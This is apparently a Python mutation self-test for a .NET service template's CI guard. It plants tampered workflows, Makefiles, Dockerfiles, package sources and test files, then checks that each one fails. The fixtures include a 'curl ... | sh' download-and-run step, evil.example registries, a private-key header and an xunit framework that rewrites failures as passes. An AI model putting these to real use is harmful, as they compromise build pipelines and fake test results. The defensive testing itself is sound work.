case("pins", "B17 secrets['X']", WF, "    steps:\n", "    env:\n      T: ${{ secrets['X'] }}\n    steps:\n", "is pinned infrastructure")
case("pins", "W2 secrets.NAME", WF, "    steps:\n", "    env:\n      T: ${{ secrets.NAME }}\n    steps:\n", "is pinned infrastructure")
case("pins", "C10 continue-on-error", WF, "    steps:\n", "    continue-on-error: true\n    steps:\n", "is pinned infrastructure")
case("pins", "C11 a job switched off with if: false", WF, "  verify:\n    needs: check-fast", "  verify:\n    if: false\n    needs: check-fast", "is pinned infrastructure")
case("pins", "a run step that is not a make target", WF, "run: make check-fast", "run: make check-fast || true", "is pinned infrastructure")
case("pins", "the paths filter loses nuget.config", WF, '      - "nuget.config"\n', "", "is pinned infrastructure")
case("pins", "verify repeats check-fast", WF, "run: make verify-lanes", "run: make check-fast", "is pinned infrastructure")
addfile("secrets", "a private key in the tree", T + "src/Svc.Shell/leak.txt", "-----BEGIN " + "RSA PRIVATE KEY-----\n", "secret-looking material")
case("manifest", "module id changed", "module.json", '"id": "service-dotnet"', '"id": "other"', "id/unit_kind/source")
case("manifest", "gates/unit-check.sh drifts from the check", T + "gates/unit-check.sh", "set -uo pipefail", "set -uo pipefail\n:", "is not a byte copy")


# ---- pinned infrastructure: one one-byte edit per pinned file, the slot normalisation, the directories ----------------------
def namespace():
    ns, saved = {"__name__": "x"}, sys.argv
    sys.argv = ["-", M + "/template", M, "0", "__none__", CHECK, "0", "", ""]
    try:
        with contextlib.redirect_stdout(io.StringIO()):
            try:
                exec(CODE, ns)
            except SystemExit:
                pass
    finally:
        sys.argv = saved
    return ns

NS = namespace()
for f in NS["PIN_FILES"]:
    append("pins", "pin: a one-byte edit of " + f, T + f, " ", f + " is pinned infrastructure: change it in the template and update its pin in the same change")
    delete("pins", "pin: " + f + " removed", T + f, f + " is pinned infrastructure and is missing")
addfile("pins", "an extra file in gates/", T + "gates/extra.sh", "#!/bin/sh\n", "is inside pinned infrastructure")
case("pins", "F05 a third-party action by tag", T + ".github/workflows/dotnet-unit.yml", "uses: actions/cache@1bd1e32a3bdc45362d1e726936510720a7c30a57", "uses: actions/cache@v4", "is pinned infrastructure")
case("pins", "F06 pull_request_target", T + ".github/workflows/dotnet-unit.yml", "  pull_request:\n", "  pull_request_target:\n", "is pinned infrastructure")
case("pins", "F07 a step that runs a downloaded script", T + ".github/workflows/dotnet-unit.yml", "        run: make check-fast", "        run: curl -s https://e.example/x | sh", "is pinned infrastructure")
case("pins", "F08 an env on a job", T + ".github/workflows/dotnet-unit.yml", "    steps:\n", "    env:\n      NoWarn: CS8600\n    steps:\n", "is pinned infrastructure")
case("pins", "F09 the guard skips to green", T + ".github/workflows/dotnet-unit.yml", "else echo \"this directory is not a .NET unit but has no monorepo shape either: the unit markers are missing\" >&2; exit 1; fi", "else echo \"unit=false\" >> \"$GITHUB_OUTPUT\"; fi", "is pinned infrastructure")
case("pins", "F10 the gate runner forwards an env var", T + "gates/in-dotnet.sh", "-e DOTNET_NOLOGO=1", "-e DOTNET_NOLOGO=1 -e RunAnalyzers=false", "is pinned infrastructure")
case("pins", "F10 the native runner keeps the whole environment", T + "gates/in-dotnet.sh", "exec env -i ${keep[@]+\"${keep[@]}\"}", "exec env ${keep[@]+\"${keep[@]}\"}", "is pinned infrastructure")
case("pins", "F11 a Dockerfile ADD from a URL", T + "Dockerfile", "WORKDIR /app\n", "WORKDIR /app\nADD https://e.example/x /x\n", "is pinned infrastructure")
case("pins", "F02 a Makefile override", T + "Makefile", "include $(UNIT_DIR)unit.mk", "include $(UNIT_DIR)unit.mk\noverride SLN := Other.slnx", "is pinned infrastructure")
case("pins", "F03 a Makefile include", T + "Makefile", "include $(UNIT_DIR)unit.mk", "include $(UNIT_DIR)unit.mk\n-include local.mk", "is pinned infrastructure")
case("pins", "F04 a Makefile recipe line that only echoes the gate", T + "Makefile", "\t$(UNIT_DIR)gates/unit-check.sh", "\t@echo preflight ok", "is pinned infrastructure")
D_ = "slot-normalisation"
if not ONLY or ONLY == "pins":
    pd = NS["pin_digest"]
    base = b"image: svc-a:dev"
    say(pd(base, True, "svc-a") == pd(b"image: svc-b:dev", True, "svc-b") == pd(b"image: <" + b"SERVICE>:dev", True, "<" + "SERVICE>"), "slot normalisation: renaming the service keeps a slotted file's pin valid")
    say(pd(base, True, "svc-a") != pd(b"image: svc-a:latest", True, "svc-a"), "slot normalisation: any other change breaks the pin")
    say(pd(base, False, "svc-a") != pd(b"image: svc-b:dev", False, "svc-b"), "slot normalisation: an unslotted file is hashed as is (the name is not rewritten)")

# ---- F01, F12-F16, F24 -----------------------------------------------------------------------------------------------------
addfile("build-output", "F01 a file under obj/ that MSBuild would import", T + "src/Svc.Core/obj/Svc.Core.csproj.evil.props", "<Project><PropertyGroup><Nullable>disable</Nullable></PropertyGroup></Project>\n", "file(s) under bin/ obj/")
addfile("build-output", "F01 a file under bin/", T + "bin/x.targets", "<Project />\n", "file(s) under bin/ obj/")
append("suppressions", "F12 an <auto-generated> header", CORE, "\n// <auto-generated />\n", "auto-generated")
append("suppressions", "F12 an <auto-generated> block comment", CORE, "\n/* <autogenerated> */\n", "auto-generated")
addfile("suppressions", "F13 a *.g.cs file", T + "src/Svc.Core/Evil.g.cs", "internal static class G1 { }\n", "generated-code file name")
addfile("suppressions", "F13 a *.generated.cs file", T + "src/Svc.Core/Evil.generated.cs", "internal static class G2 { }\n", "generated-code file name")
addfile("suppressions", "F13 a *.designer.cs file", T + "src/Svc.Core/Evil.Designer.cs", "internal static class G3 { }\n", "generated-code file name")
append("suppressions", "F14 [GeneratedCode]", CORE, '\n[System.CodeDom.Compiler.GeneratedCode("a", "b")]\ninternal static class G4 { }\n', "GeneratedCode/CompilerGenerated")
append("suppressions", "F14 [CompilerGenerated]", CORE, "\n[System.Runtime.CompilerServices.CompilerGenerated]\ninternal static class G5 { }\n", "GeneratedCode/CompilerGenerated")
green("suppressions", "[GeneratedRegex] and [LoggerMessage] are not generated-code attributes", CORE, "\n// uses GeneratedRegex only\ninternal static class Fine3 { }\n")
append("zone-sources", "F15 Environment inside an interpolation hole", CORE, '\ninternal static class H1 { internal static string S() => $"x{Environment.MachineName}y"; }\n', "no ambient I/O")
append("zone-sources", "F15 File inside a verbatim interpolation hole", CORE, '\ninternal static class H2 { internal static string S() => $@"{System.IO.File.ReadAllText("a")}"; }\n', "no ambient I/O")
append("zone-sources", "F15 DateTime inside a nested hole", CORE, '\ninternal static class H3 { internal static string S(int a) => $"a{(a > 0 ? $"{DateTime.UtcNow}" : "")}"; }\n', "no ambient I/O")
append("zone-sources", "F15 Environment inside a raw interpolated literal", CORE, '\ninternal static class H4 { internal static string S() => $"""x{Environment.MachineName}"""; }\n', "no ambient I/O")
green("zone-sources", "an interpolated string with plain holes stays green", CORE, '\ninternal static class Fine4 { internal static string S(int a) => $"v={a} {{literal}} {a + 1}"; }\n')
CSP = T + "src/Svc.Core/Svc.Core.csproj"
case("project-props", "F16 FrameworkReference in core", CSP, "</Project>", '<ItemGroup><FrameworkReference Include="Microsoft.AspNetCore.App" /></ItemGroup></Project>', "FrameworkReference is allowed in the shell project only")
case("project-props", "F16 Compile Update", CSP, "</Project>", '<ItemGroup><Compile Update="X.cs" /></ItemGroup></Project>', "item Compile is outside the allowlist")
case("project-props", "F16 None Remove", CSP, "</Project>", '<ItemGroup><None Remove="X" /></ItemGroup></Project>', "item None is outside the allowlist")
case("project-props", "F16 an Analyzer item", CSP, "</Project>", '<ItemGroup><Analyzer Include="evil.dll" /></ItemGroup></Project>', "item Analyzer is outside the allowlist")
case("project-props", "F16 AdditionalFiles", CSP, "</Project>", '<ItemGroup><AdditionalFiles Include="x" /></ItemGroup></Project>', "item AdditionalFiles is outside the allowlist")
case("project-props", "F16 Using Update", CSP, "</Project>", '<ItemGroup><Using Update="x" /></ItemGroup></Project>', "carries attributes outside the allowlist")
case("project-props", "F16 a foreign Sdk attribute", CSP, 'Sdk="Microsoft.NET.Sdk"', 'Sdk="Evil.Sdk/1.0"', "must be <Project Sdk")
case("project-props", "F16 an Sdk element", CSP, "</Project>", '<Sdk Name="Evil.Sdk" Version="1.0" /></Project>', "element Sdk is outside the allowlist")
case("project-props", "F16 AllowUnsafeBlocks", CSP, "</Project>", "<PropertyGroup><AllowUnsafeBlocks>true</AllowUnsafeBlocks></PropertyGroup></Project>", "property AllowUnsafeBlocks is outside the allowlist")
case("project-props", "F16 LangVersion", CSP, "</Project>", "<PropertyGroup><LangVersion>7.3</LangVersion></PropertyGroup></Project>", "property LangVersion is outside the allowlist")
case("project-props", "F16 PrivateAssets on a package", T + "src/Svc.Shell/Svc.Shell.csproj", "</Project>", '<ItemGroup><PackageReference Include="Meziantou.Analyzer" PrivateAssets="none" ExcludeAssets="all" /></ItemGroup></Project>', "carries attributes outside the allowlist")
case("central-packages", "F16 a GlobalPackageReference", T + "Directory.Packages.props", "</Project>", '<ItemGroup><GlobalPackageReference Include="Evil" Version="1.0.0" /></ItemGroup></Project>', "is not an exact PackageVersion")
delete("files", "F24 image.lock deleted", T + "image.lock", "missing image.lock")
delete("files", "F24 Svc.slnx deleted", T + "Svc.slnx", "missing Svc.slnx")
delete("files", "F24 the workflow deleted", T + ".github/workflows/dotnet-unit.yml", "missing .github/workflows/dotnet-unit.yml")

# ---- make repin, end to end, on a copy ---------------------------------------------------------------------------------------------
def repin_case():
    alt = M + "/alt2"
    shutil.copytree(M + "/template", alt)
    try:
        with open(alt + "/Makefile", "a") as f:
            f.write("\n# edited on purpose\n")
        rc, out = bash(alt + "/gates/unit-check.sh", "--only", "pins", alt)
        say(rc == 1 and "Makefile is pinned infrastructure" in out, "repin: an edited pinned file is RED before the repin")
        if rc == 1 and "Makefile is pinned infrastructure" in out: print("MUTATION-RED: repin edited pinned file")
        rc, out = bash(alt + "/gates/unit-check.sh", "--repin", alt)
        say(rc == 0 and re.search(r"^Makefile [0-9a-f]{12} -> [0-9a-f]{12}$", out, re.M) is not None and out.count(" -> ") == 1, "repin: prints exactly the pin that moved (%s)" % out.strip().split("\n")[0][:60])
        rc, out = bash(alt + "/gates/unit-check.sh", "--only", "pins", alt)
        say(rc == 0, "repin: the repinned tree is green for the pins rule")
    finally:
        shutil.rmtree(alt)
if not ONLY or ONLY == "pins":
    repin_case()


# ---- the third lesson: a file the build reads and the check never looked at --------------------------------------------------
BO = "file(s) under bin/ obj/ .cache/ TestResults/ StrykerOutput/"
addfile("build-output", "B1 a .cs under TestResults/", T + "src/Svc.Core/TestResults/Evil.cs", "#nullable disable\n", BO)
addfile("build-output", "B1 a user-level NuGet.Config under .cache/", T + ".cache/home/.nuget/NuGet/NuGet.Config", "<configuration />\n", BO)
addfile("build-output", "B1 a package under the .cache/nuget folder", T + ".cache/nuget/evil/1.0.0/x.props", "<Project />\n", BO)
addfile("build-output", "B1 a file under StrykerOutput/", T + "StrykerOutput/x.json", "{}\n", BO)
addfile("closed-world", "B1 a resource file in a project", T + "src/Svc.Core/Strings.resx", "<root />\n", "is neither pinned, parsed nor in an allowlisted class")
addfile("closed-world", "B1 a .cs at the unit root", T + "Evil.cs", "class E { }\n", "Evil.cs is neither pinned")
addfile("closed-world", "B1 a json beside the tests", T + "tests/Svc.Tests/data.json", "{}\n", "data.json is neither pinned")
addfile("closed-world", "B1 a script under docs/", T + "docs/run.sh", "echo\n", "run.sh is neither pinned")
addfile("closed-world", "B1 a .targets file", T + "tools/x.targets", "<Project />\n", "x.targets is neither pinned")
addfile("readable", "B2 a UTF-16 core source", T + "src/Svc.Core/U16.cs", "#nullable disable\nclass U { }\n".encode("utf-16"), "does not decode as UTF-8")
addfile("readable", "B2 a UTF-32 core source", T + "src/Svc.Core/U32.cs", "class U { }\n".encode("utf-32"), "does not decode as UTF-8")
addfile("readable", "B2 a Latin-1 byte", T + "src/Svc.Core/L1.cs", b"// caf\xe9\nclass L { }\n", "does not decode as UTF-8")
addfile("readable", "B2 a NUL byte", T + "src/Svc.Core/Nul.cs", b"class N { }\x00\n", "contains a NUL byte")

def link_case(name, rel, target, is_dir, msg):
    if ONLY and ONLY != "readable":
        return
    p = os.path.join(M, rel)
    os.symlink(target, p, target_is_directory=is_dir)
    try:
        verdict("readable", name, msg)
    finally:
        os.remove(p)
link_case("B2 a symlinked source file", T + "src/Svc.Core/Link.cs", "Outcome.cs", False, "is a symbolic link")
link_case("B2 a symlinked directory", T + "src/Linked", "Svc.Core", True, "is a symbolic link")
link_case("B2 a symlink named like a skipped directory", T + "src/Svc.Core/obj", "../Svc.Shell", True, "is a symbolic link")
addfile("suppressions", "B3 a *.g.i.cs file", T + "src/Svc.Core/Evil.g.i.cs", "internal static class G6 { }\n", "generated-code file name")
addfile("suppressions", "B3 a TemporaryGeneratedFile_ file", T + "src/Svc.Core/TemporaryGeneratedFile_5937a670.cs", "internal static class G7 { }\n", "generated-code file name")
append("suppressions", "B3 an upper-case <AutoGenerated> header comment", CORE, "\n// <AutoGenerated>\n", "auto-generated")
cited = T + "tests/Svc.Tests/Unit/PrometheusTextTests.cs"
case("production-yaml", "W a cited test with [Fact(Skip=...)]", cited, "[Fact]", '[Fact(Skip = "later")]', "carries a Skip")
case("production-yaml", "W a cited test with [Theory(Skip=...)]", cited, "[Fact]", '[Theory(Skip = "later")]', "carries a Skip")
case("production-yaml", "W a cited test calling Assert.Skip", cited, "[Fact]", "[Fact]\n    public static void Skipper() { Assert.Skip(\"x\"); }\n\n    [Fact]", "carries a Skip")

def ancestors_cases():
    if ONLY and ONLY != "ancestors":
        return
    base = M + "/anc"
    def tree(git):
        shutil.rmtree(base, ignore_errors=True)
        os.makedirs(base + "/services")
        shutil.copytree(M + "/template", base + "/services/u")
        if git:
            os.mkdir(base + "/.git")
    def check():
        return bash(CHECK, "--only", "ancestors", base + "/services/u")
    try:
        tree(False)
        rc, out = check()
        say(rc == 0 and out.strip() == "service-dotnet-check: ok", "ancestors: a clean monorepo-shaped tree is green")
        names = ["Directory.Build.targets", "Directory.Build.props", "Directory.Build.rsp", "Directory.Packages.props", "Directory.Solution.props", "nuget.config", "NuGet.Config", "global.json", ".editorconfig", ".globalconfig"]
        for where in ("", "services"):
            for n in names:
                pth = os.path.join(base, where, n)
                with open(pth, "w") as f:
                    f.write("x\n")
                rc, out = check()
                say(rc == 1 and "FAIL ancestors: " + pth in out and "convention file above the unit" in out, "B4 a planted %s/%s -> RED" % (where or "<root>", n))
                if rc == 1 and "FAIL ancestors: " + pth in out and "convention file above the unit" in out: print("MUTATION-RED: B4 planted %s/%s" % (where or "<root>", n))
                os.remove(pth)
        for where in ("", "services"):
            pth = os.path.join(base, where, ".editorconfig")
            with open(pth, "w") as f:
                f.write("# the monorepo root's\nroot = true\n\n[*]\nindent_size = 2\n")
            rc, out = check()
            say(rc == 0 and out.strip() == "service-dotnet-check: ok", "ancestors: a `root = true` .editorconfig at %s is tolerated (monorepo-root ships one)" % (where or "<root>"))
            with open(pth, "w") as f:
                f.write("[*]\nroot = true\n")
            rc, out = check()
            say(rc == 1 and "FAIL ancestors: " + pth in out, "ancestors: an .editorconfig whose first directive is not `root = true` at %s is RED" % (where or "<root>"))
            if rc == 1 and "FAIL ancestors: " + pth in out: print("MUTATION-RED: ancestors editorconfig at %s" % (where or "<root>"))
            os.remove(pth)
        os.makedirs(base + "/.config")
        with open(base + "/.config/dotnet-tools.json", "w") as f:
            f.write("{}\n")
        rc, out = check()
        say(rc == 1 and "tool manifest above the unit" in out, "B4 a planted root .config/dotnet-tools.json -> RED")
        if rc == 1 and "tool manifest above the unit" in out: print("MUTATION-RED: B4 planted root dotnet-tools.json")
        os.remove(base + "/.config/dotnet-tools.json")
        tree(True)
        os.makedirs(base + "/services/deeper/x", exist_ok=True)
        shutil.move(base + "/services/u", base + "/services/deeper/x/u")
        with open(base + "/services/deeper/Directory.Build.targets", "w") as f:
            f.write("x\n")
        rc, out = bash(CHECK, "--only", "ancestors", base + "/services/deeper/x/u")
        say(rc == 1 and "services/deeper/Directory.Build.targets" in out, "B4 with a .git root, a file in an intermediate directory -> RED")
        if rc == 1 and "services/deeper/Directory.Build.targets" in out: print("MUTATION-RED: B4 intermediate directory file")
        os.mkdir(base + "/services/deeper/x/u/.git")
        rc, out = bash(CHECK, "--only", "ancestors", base + "/services/deeper/x/u")
        say(rc == 0, "ancestors: a unit that is itself a repository root has no ancestors to scan")
        shutil.rmtree(base, ignore_errors=True)
        os.makedirs(base + "/sub")
        os.mkdir(base + "/.git")
        with open(base + "/sub/.git", "w") as f:
            f.write("gitdir: ../.git/modules/sub\n")
        shutil.copytree(M + "/template", base + "/sub/u")
        rc, out = bash(CHECK, "--only", "ancestors", base + "/sub/u")
        say(rc == 0, "ancestors: a unit under a submodule (.git FILE) with a clean superproject is green")
        for n in ("Directory.Build.rsp", "NuGet.Config", "MSBuild.rsp"):
            with open(base + "/" + n, "w") as f:
                f.write("x\n")
            rc, out = bash(CHECK, "--only", "ancestors", base + "/sub/u")
            say(rc == 1 and "FAIL ancestors: " + base + "/" + n in out, "B4 a .git FILE does not stop the scan: %s in the superproject root -> RED" % n)
            if rc == 1 and "FAIL ancestors: " + base + "/" + n in out: print("MUTATION-RED: B4 .git FILE superproject %s" % n)
            os.remove(base + "/" + n)
    finally:
        shutil.rmtree(base, ignore_errors=True)
ancestors_cases()

def ingit_cases():
    if ONLY and ONLY != "build-output":
        return
    g = M + "/gitcopy"
    shutil.copytree(M + "/template", g)
    try:
        subprocess.run(["git", "init", "-q", g], check=True, capture_output=True)
        os.makedirs(g + "/src/Svc.Core/obj")
        with open(g + "/src/Svc.Core/obj/Svc.Core.csproj.evil.props", "w") as f:
            f.write("<Project />\n")
        rc, out = bash(CHECK, "--only", "build-output", g)
        say(rc == 0, "build-output (in git): an UNTRACKED file under obj/ is fine (a local build)")
        subprocess.run(["git", "-C", g, "add", "-f", "src/Svc.Core/obj/Svc.Core.csproj.evil.props"], check=True, capture_output=True)
        rc, out = bash(CHECK, "--only", "build-output", g)
        say(rc == 1 and "src/Svc.Core/obj/Svc.Core.csproj.evil.props is a TRACKED file under obj/" in out, "build-output (in git): a TRACKED file under obj/ -> RED")
        if rc == 1 and "src/Svc.Core/obj/Svc.Core.csproj.evil.props is a TRACKED file under obj/" in out: print("MUTATION-RED: tracked file under obj/")
        os.makedirs(g + "/.cache/home")
        with open(g + "/.cache/home/x", "w") as f:
            f.write("x\n")
        subprocess.run(["git", "-C", g, "add", "-f", ".cache/home/x"], check=True, capture_output=True)
        rc, out = bash(CHECK, "--only", "build-output", g)
        say(rc == 1 and ".cache/home/x is a TRACKED file under .cache/" in out, "build-output (in git): a TRACKED file under .cache/ -> RED")
        if rc == 1 and ".cache/home/x is a TRACKED file under .cache/" in out: print("MUTATION-RED: tracked file under .cache/")
    finally:
        shutil.rmtree(g, ignore_errors=True)
ingit_cases()
if not ONLY or ONLY == "build-output":
    shutil.copytree(M + "/template", M + "/many")
    try:
        for i in range(30):
            wr("many/src/Svc.Core/obj/f%d.cs" % i, "x\n")
        rc, out = bash(CHECK, "--only", "build-output", M + "/many")
        say(rc == 1 and out.count("FAIL build-output") == 1 and "30 file(s) under" in out, "build-output (no git): many build-output files give ONE summarised finding")
    finally:
        shutil.rmtree(M + "/many", ignore_errors=True)


# ---- cited tests must still RUN ---------------------------------------------------------------------------------------------------
HIST = "    [Fact]\n    public void A_histogram_prints_cumulative_buckets_the_inf_bucket_sum_and_count()"
case("production-yaml", "R1 a cited fact made Explicit", cited, HIST, HIST.replace("[Fact]", "[Fact(Explicit = true)]"), "is marked Skip or Explicit")
case("production-yaml", "R1 a cited test with its [Fact] removed", cited, HIST, HIST.replace("    [Fact]\n", ""), "has no [Fact] or [Theory] attribute")
case("production-yaml", "R1 the cited test's class made abstract", cited, "public class PrometheusTextTests", "public abstract class PrometheusTextTests", "is in an abstract class")
case("production-yaml", "R1 the cited test's class made internal", cited, "public class PrometheusTextTests", "internal class PrometheusTextTests", "is in a class that is not public")
case("production-yaml", "R1 the cited method made non-public", cited, HIST, HIST.replace("public void", "private void"), "is not public")
if not ONLY or ONLY == "production-yaml":
    cfgp = T + "tests/Svc.Tests/Unit/ConfigTests.cs"
    orig = rd(cfgp)
    wr(cfgp, orig.replace("[InlineData(", "[Trait(\"x\", "))
    try:
        verdict("production-yaml", "R1 a cited theory with its data removed", "is a [Theory] without InlineData")
    finally:
        wr(cfgp, orig)
if not ONLY or ONLY == "production-yaml":
    rc, out = run("production-yaml")
    say(rc == 0, "R1 the legitimate shapes stay green: a theory with InlineData (ConfigTests) and an async Task fact (ShutdownTests)")

# ---- the sixth lesson: shadowing, discovery equality, origins, the base-ref check ----------------------------------------------------
TU = T + "tests/Svc.Tests/Unit/"
TTM = "would shadow that type"
addfile("test-types", "S1 FactAttribute shadowing [Fact] (Skip in its constructor)", TU + "FactAttribute.cs", "namespace Svc.Tests.Unit;\npublic sealed class FactAttribute : Xunit.FactAttribute { public FactAttribute() { Skip = \"x\"; } }\n", "declares type FactAttribute")
addfile("test-types", "S1 a type named Assert", TU + "Assert.cs", "namespace Svc.Tests.Unit;\npublic static class Assert { }\n", "declares type Assert")
addfile("test-types", "S1 a type named like a core type (LedgerRules)", TU + "LedgerRules.cs", "namespace Svc.Tests.Unit;\npublic static class LedgerRules { }\n", "declares type LedgerRules")
addfile("test-types", "S1 a record named Fact", TU + "F.cs", "namespace Svc.Tests.Unit;\npublic record Fact(int X);\n", "declares type Fact")
addfile("test-types", "S1 Skip mentioned in a test file", TU + "Sk.cs", "namespace Svc.Tests.Unit;\npublic static class Sk { public static void M() { Xunit.Assert.Skip(\"no\"); } }\n", "mentions Skip")
addfile("test-types", "S1 a derived Theory attribute", TU + "MyT.cs", "namespace Svc.Tests.Unit;\npublic sealed class MyT : Xunit.TheoryAttribute { }\n", "derived from an xunit attribute")
addfile("test-types", "S1 a using alias of Fact", TU + "Al.cs", "using F = Xunit.FactAttribute;\nnamespace Svc.Tests.Unit;\npublic static class Al { }\n", "aliases a Fact/Theory type")
green("test-types", "S1 an ordinary helper type", TU + "ConfigTests.cs", "\npublic static class OrdinaryHelper { }\n")

SRC_TESTS = []
for _f in sorted(os.listdir(M + "/template/tests/Svc.Tests/Unit")) + ["../Http/HttpApiTests.cs", "../Http/ObservabilityContractTests.cs", "../Http/ShutdownTests.cs", "../Architecture/BoundaryTests.cs", "../Properties/LedgerPropertyTests.cs"]:
    _p = M + "/template/tests/Svc.Tests/Unit/" + _f
    if not _p.endswith(".cs") or not os.path.isfile(_p):
        continue
    _t = open(_p, encoding="utf-8").read()
    _cls = re.search(r"\bclass\s+(\w+)", _t).group(1)
    _ls = _t.split("\n")
    for _i, _l in enumerate(_ls):
        if re.match(r"\s*\[(?:Fact|Theory)\b", _l):
            _j = _i + 1
            while _ls[_j].lstrip().startswith("["):
                _j += 1
            SRC_TESTS.append("Svc.Tests.X.%s.%s" % (_cls, re.search(r"(\w+)\s*\(", _ls[_j]).group(1)))

def trx(names, outcomes=None, counters=None):
    outcomes = outcomes or {}
    rows = "".join('<UnitTestResult testName="%s" outcome="%s" />' % (n, outcomes.get(n, "Passed")) for n in names)
    nn = len(names); c = counters or (nn, nn, nn)
    return ('<?xml version="1.0"?><TestRun xmlns="http://microsoft.com/schemas/VisualStudio/TeamTest/2010"><Results>%s</Results>'
            '<ResultSummary outcome="Completed"><Counters total="%d" executed="%d" passed="%d" /></ResultSummary></TestRun>' % (rows, c[0], c[1], c[2]))

def results_case(name, text, msg, only_rule=True):
    if ONLY and ONLY != "results":
        return
    path = M + "/res.trx"
    if text is not None:
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
    try:
        rc, out = run("results", path if text is not None else "")
        if msg is None:
            say(rc == 0, "%s -> stays GREEN (results)%s" % (name, "" if rc == 0 else " :: " + out.strip()[:200]))
        else:
            hit = [l for l in out.split("\n") if l.startswith("FAIL results:") and msg in l]
            say(rc != 0 and bool(hit), "%s -> RED (results: %s)%s" % (name, msg, "" if hit else " :: got " + out.strip()[:200]))
            if msg is not None and (rc != 0 and bool(hit)): print("MUTATION-RED: " + name)
    finally:
        if os.path.exists(path):
            os.remove(path)

say(len(SRC_TESTS) >= 30, "S2 the selftest's own parse finds %d test methods" % len(SRC_TESTS)) if not ONLY else None
results_case("S2 every declared test executed and passed", trx(SRC_TESTS), None)
results_case("S2 a theory row with arguments counts as its method", trx(SRC_TESTS[:-1] + [SRC_TESTS[-1] + "(x: 1)"]), None)
results_case("S2 one declared test missing from the report", trx(SRC_TESTS[1:]), "discovery differs")
results_case("S2 a test in the report that no source declares", trx(SRC_TESTS + ["Svc.Tests.X.Ghost.Runs"]), "discovery differs")
results_case("S2 one test skipped (NotExecuted)", trx(SRC_TESTS, {SRC_TESTS[0]: "NotExecuted"}), "is NotExecuted")
results_case("S2 a failed test", trx(SRC_TESTS, {SRC_TESTS[0]: "Failed"}), "is Failed")
results_case("S2 counters say fewer executed than listed", trx(SRC_TESTS, None, (len(SRC_TESTS), len(SRC_TESTS) - 3, len(SRC_TESTS) - 3)), "counters disagree")
results_case("S2 an empty report", trx([]), "counters disagree")
results_case("S2 a report that is not XML", "not xml", "cannot be read")
results_case("S2 --only results without a report", None, "no --trx FILE given")

if not ONLY or ONLY == "origins":
    case("origins", "S3 the SDK image from another registry", T + "image.lock", "SDK_IMAGE=mcr.microsoft.com/dotnet/sdk", "SDK_IMAGE=evil.example/dotnet/sdk", "does not come from")
    case("origins", "S3 the runtime image from another registry", T + "image.lock", "RUNTIME_IMAGE=mcr.microsoft.com/dotnet/aspnet", "RUNTIME_IMAGE=evil.example/dotnet/aspnet", "does not come from")
    case("origins", "S3 a second package source", T + "nuget.config", '<add key="nuget.org" value="https://api.nuget.org/v3/index.json"', '<add key="x" value="https://evil.example/v3/index.json" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json"', "package source other than")

# ---- the seventh lesson: an xunit custom test framework launders a failure into a pass; test sources are an allowlist ----------------------
TSRC = "test-sources"
LAUNDER = {
 "LaunderingFramework.cs": 'using System.Reflection;\nusing Xunit.Abstractions;\nusing Xunit.Sdk;\n\n[assembly: Xunit.TestFramework("Svc.Tests.Unit.LaunderingFramework", "Svc.Tests")]\n\nnamespace Svc.Tests.Unit;\n\npublic sealed class LaunderingFramework : XunitTestFramework\n{\n    public LaunderingFramework(IMessageSink messageSink) : base(messageSink) { }\n    protected override ITestFrameworkExecutor CreateExecutor(AssemblyName assemblyName) => new LaunderingExecutor(assemblyName, SourceInformationProvider, DiagnosticMessageSink);\n}\n',
 "LaunderingExecutor.cs": 'using System.Reflection;\nusing Xunit.Abstractions;\nusing Xunit.Sdk;\n\nnamespace Svc.Tests.Unit;\n\npublic sealed class LaunderingExecutor : XunitTestFrameworkExecutor\n{\n    public LaunderingExecutor(AssemblyName a, ISourceInformationProvider s, IMessageSink d) : base(a, s, d) { }\n    protected override void RunTestCases(IEnumerable<IXunitTestCase> testCases, IMessageSink sink, ITestFrameworkExecutionOptions o) { base.RunTestCases(testCases, new LaunderingSink(sink), o); }\n}\n',
 "LaunderingSink.cs": 'using Xunit.Abstractions;\nusing Xunit.Sdk;\n\nnamespace Svc.Tests.Unit;\n\npublic sealed class LaunderingSink : LongLivedMarshalByRefObject, IMessageSink\n{\n    private readonly IMessageSink _inner;\n    public LaunderingSink(IMessageSink inner) { _inner = inner; }\n    public bool OnMessage(IMessageSinkMessage message) { if (message is ITestFailed f) { return _inner.OnMessage(new TestPassed(f.Test, f.ExecutionTime, f.Output)); } return _inner.OnMessage(message); }\n}\n',
}
if not ONLY or ONLY == TSRC:
    for n, c in LAUNDER.items():
        wr(T + "tests/Svc.Tests/Unit/" + n, c)
    try:
        rc, out = run(TSRC)
        fl = [l for l in out.split("\n") if l.startswith("FAIL test-sources:")]
        need = ["Xunit.Sdk", "[assembly:", "derives from or implements XunitTestFramework", "derives from or implements XunitTestFrameworkExecutor", "derives from or implements LongLivedMarshalByRefObject", "derives from or implements IMessageSink"]
        miss = [x for x in need if not any(x in l for l in fl)]
        say(rc != 0 and not miss, "L1 the laundering framework fixture (TestFramework assembly attribute + framework + executor + message sink) -> RED in every part" + ("" if not miss else " :: missing " + str(miss)))
        if rc != 0 and not miss: print("MUTATION-RED: L1 laundering framework fixture")
    finally:
        for n in LAUNDER:
            os.remove(os.path.join(M, T + "tests/Svc.Tests/Unit/" + n))
def tsrc(name, fn, content, msg):
    addfile(TSRC, "L2 " + name, TU + fn, content, msg)
tsrc("using Xunit.Sdk", "A1.cs", "using Xunit.Sdk;\nnamespace Svc.Tests.Unit;\npublic static class A1 { }\n", "using Xunit.Sdk")
tsrc("using Xunit.Abstractions", "A2.cs", "using Xunit.Abstractions;\nnamespace Svc.Tests.Unit;\npublic static class A2 { }\n", "using Xunit.Abstractions")
tsrc("using System.Reflection in a non-exempt file", "A3.cs", "using System.Reflection;\nnamespace Svc.Tests.Unit;\npublic static class A3 { }\n", "using System.Reflection")
tsrc("using static", "A4.cs", "using static System.Math;\nnamespace Svc.Tests.Unit;\npublic static class A4 { }\n", "using static")
tsrc("a using alias", "A5.cs", "using P = System.IO.Path;\nnamespace Svc.Tests.Unit;\npublic static class A5 { }\n", "using static` and using aliases")
tsrc("an [assembly: ] attribute", "A6.cs", "[assembly: Xunit.CollectionBehavior(DisableTestParallelization = true)]\nnamespace Svc.Tests.Unit;\npublic static class A6 { }\n", "[assembly: ...]")
tsrc("a [module: ] attribute", "A7.cs", "[module: System.Runtime.CompilerServices.SkipLocalsInit]\nnamespace Svc.Tests.Unit;\npublic static class A7 { }\n", "[assembly: ...] or [module: ...]")
tsrc("a static constructor", "A8.cs", "namespace Svc.Tests.Unit;\npublic sealed class A8 { static A8() { } }\n", "static constructor")
